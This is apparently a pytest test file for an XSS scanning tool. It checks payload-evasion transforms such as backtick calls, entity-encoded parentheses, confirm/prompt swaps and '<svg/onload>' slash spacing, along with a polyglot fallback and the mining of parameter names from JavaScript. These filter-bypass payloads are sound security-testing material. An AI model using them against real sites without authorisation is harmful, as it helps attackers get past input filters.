"""Matrix-driven evasion + JS-source param mining + polyglot fallback."""
from crossinjector import evasion, parammine
from crossinjector.contexts import Context
from crossinjector.findings import CharMatrix
from crossinjector.payloads import candidates_for


def _m(**status):
    return CharMatrix(status)


def test_parens_to_backtick_when_blocked():
    m = _m(**{"(": "stripped", ")": "stripped", "`": "literal"})
    out = evasion.expand(["alert(5)"], Context.HTML_TEXT, m, "5")
    assert "alert`5`" in out


def test_parens_to_entities_in_html_context():
    m = _m(**{"(": "stripped", ")": "stripped"})
    out = evasion.expand(["<svg onload=alert(5)>"], Context.HTML_TEXT, m, "5")
    assert "<svg onload=alert&#40;5&#41;>" in out


def test_no_mutation_when_parens_survive():
    m = _m(**{"(": "literal", ")": "literal", "`": "literal"})
    out = evasion.expand(["alert(5)"], Context.HTML_TEXT, m, "5")
    assert out == ["alert(5)"]              # nothing to evade


def test_alternate_sinks_when_parens_blocked():
    # parens stripped => a filter is active; offer confirm`x`/prompt`x` (no parens,
    # different keyword) to beat filters that also target the word "alert"
    m = _m(**{"(": "stripped", ")": "stripped", "`": "literal"})
    out = evasion.expand(["alert(5)"], Context.HTML_TEXT, m, "5")
    assert "confirm`5`" in out
    assert "prompt`5`" in out


def test_no_alternate_sink_when_parens_survive():
    # healthy target: alert(x) works, don't spray alternate sinks
    m = _m(**{"(": "literal", ")": "literal", "`": "literal"})
    out = evasion.expand(["alert(5)"], Context.HTML_TEXT, m, "5")
    assert not any("confirm" in p or "prompt" in p for p in out)


def test_space_to_slash_when_slash_survives():
    m = _m(**{"/": "literal"})
    out = evasion.expand(["<svg onload=x>"], Context.HTML_TEXT, m, "5")
    assert "<svg/onload=x>" in out


def test_base_candidates_come_first_and_dedupe():
    m = _m(**{"(": "literal", ")": "literal"})
    out = evasion.expand(["a", "b", "a"], Context.HTML_TEXT, m, "5")
    assert out == ["a", "b"]


# ---------------- polyglot fallback ----------------

def test_polyglot_offered_for_unknown_context():
    m = _m(**{"<": "literal", ">": "literal"})
    cands = candidates_for(Context.UNKNOWN, m)
    assert cands, "UNKNOWN context with surviving <> should offer a polyglot"
    assert any(c.technique == "polyglot" for c in cands)


# ---------------- JS-source param mining ----------------

def test_names_from_js_urlsearchparams():
    js = "new URLSearchParams(location.search).get('redirect');"
    assert "redirect" in parammine.names_from_js(js)


def test_names_from_js_bracket_and_helper():
    js = "var a=params['userId']; getParameterByName('token');"
    names = parammine.names_from_js(js)
    assert "userId" in names and "token" in names
